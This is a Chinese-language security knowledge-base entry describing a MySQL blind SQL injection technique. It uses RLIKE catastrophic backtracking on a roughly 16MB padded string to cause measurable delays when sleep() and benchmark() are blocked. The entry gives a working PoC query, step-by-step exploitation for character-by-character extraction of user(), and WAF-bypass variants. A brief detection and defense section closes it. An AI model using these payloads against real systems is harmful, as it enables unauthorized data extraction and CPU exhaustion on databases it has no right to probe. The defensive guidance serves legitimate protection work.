---
id: web-generic-sqli-mysql-rlike-backtracking-time-blind
title: MySQL RLIKE 灾难性回溯时间盲注：concat(rpad(1,999999,'a')×16) 配 '(a.*)+…b' 正则，条件为真时 CPU 回溯延时数秒
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-rlike-catastrophic-backtracking-time-blind
tags:
- sqli
- mysql
- blind
- time-based
- rlike
- regex
- backtracking
- waf-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1303
  verified_at: '2026-12-15T12:19:18+08:00'
  notes: 已对照原文核对：concat(rpad(1,999999,'a')×16) 配 '(a.*)+…' 回溯正则、if(mid(user(),1,1)='r'...) 延时 3.83s 与条件假 0.00s 均与原文一致；已修正 PoC 条件假分支注释（原文为 1 row in set (0.00 sec) 而非 Empty set）；原文未标版本，无 CVE。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-rlike-backtracking-time-blind/
draft: false
kb_aliases:
- RLIKE 正则回溯盲注
- 正则 DOS 时间盲注
- rpad concat rlike 延时
- 正则回溯延时 替代 sleep
- catastrophic backtracking sqli
---

## 一句话结论

`sleep()`/`benchmark()` 被过滤时，可用 RLIKE 的灾难性回溯做时间盲注：`if(条件, concat(rpad(1,999999,'a')×16) RLIKE '(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+b', 1)`——条件为真时在超长 a 串上跑高回溯正则，CPU 计算数秒（原文实测 3.83s），条件为假立即返回（0.00s），响应时长即 oracle；原理与 benchmark 类似（重复计算消耗 CPU）。

## 原理

- `rpad(1,999999,'a')` 造出约 100 万个 'a' 的字符串，`concat` 拼 16 次得到约 16MB 的 a 串。
- `RLIKE '(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+b'`：7 个 `(a.*)+` 分组对长串做匹配，末尾要求出现 b，串中没有 b → 引擎在失败前要尝试海量分组切分方式（灾难性回溯 / catastrophic backtracking），消耗大量 CPU 时间。
- 套进 `if(cond, <rlike 表达式>, 1)`：cond 为真才求值正则 → 延时；cond 为假直接返回 1 → 0.00s。原文用 `mid(user(),1,1)='s'/'r'` 判断首字符。
- 原文实测：`... and if(mid(user(),1,1)='r', concat(...16×rpad...) RLIKE '...(a.*)+...cd',1);` → Empty set (3.83 sec)；另一条件假时为 0.00 sec。
- 局限：延时依赖 MySQL 正则引擎实现（MySQL 5.x 的 Henry Spencer 引擎会回溯；MySQL 8 换 ICU 后行为不同）、CPU 消耗大、耗时不稳定，仅作 sleep/benchmark/笛卡尔积/GET_LOCK 之外的备用时间原语。

## 触发条件

- 存在 SQL 注入，可执行 `if`/`case when`、`rlike`/`regexp`、`concat`、`rpad` 等函数。
- `sleep`/`benchmark` 等被过滤或不可用；`rlike` 未被禁。
- MySQL 5.x 类正则引擎（高回溯），且目标允许单查询跑数秒。

## 利用步骤

1. 确认 `rlike`、`rpad` 可用，响应时间可观察。
2. 构造长串：`concat(rpad(1,999999,'a'), …共 16 次)`（可按目标调整次数/长度控制延时）。
3. 构造回溯正则：`'(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+b'`。
4. 把条件写入 if：`if(mid((select user()),1,1)='x', concat(...) RLIKE '...', 1)`，观察是否稳定延时约 3s。
5. 逐字符提取数据（也可用 case when 替代 if）。

## PoC

```sql
-- 条件真 → 延时（原文实测 3.83 sec）
select * from flag where flag='1' and if(mid(user(),1,1)='r',
  concat(rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'),rpad(1,999999,'a'))
  RLIKE '(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+cd', 1);
-- Empty set (3.83 sec)

-- 条件假 → 立即返回（原文实测 0.00 sec）
select * from flag where flag='1' and if(mid(user(),1,1)='s',
  concat(rpad(1,999999,'a'), ...同上... ) RLIKE '(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+(a.*)+b', 1);
-- 1 row in set (0.00 sec)（条件为假，if 返回 1，flag 行命中）
```

## 变体与关联

- 时间盲注替代原语：[[web-generic-sqli-blind-filter-bypass-functions]]（提到复杂正则回溯/笛卡尔积是 SLEEP/BENCHMARK 被禁时的耗时手段，未给出具体 payload）、[[web-generic-sqli-cartesian-product-time-blind]]（笛卡尔积）、[[web-generic-sqli-getlock-web-session-layout-waf-bypass]]（GET_LOCK 跨会话）。
- 变体：调整 rpad 次数 / 正则分组数 / 串长控制延时；用 `case when ... then <rlike> else 1 end` 替代 if；末尾字符改为串中不存在的序列。
- 边界：MySQL 8 用 ICU 正则，回溯行为不同需实测；耗 CPU 大、延时不稳；`rpad`/`rlike` 被 WAF 拦时不成立。

## 检测与防御

- WAF 拦截 `rlike`/`regexp` 与 `rpad(` 大数字参数组合；限制单查询执行时间（max_execution_time）、对慢查询限流。
- 检测：长时间 CPU 的查询、payload 中含 `rpad(1,` 大数 + `rlike '(a.*)+` 模式。
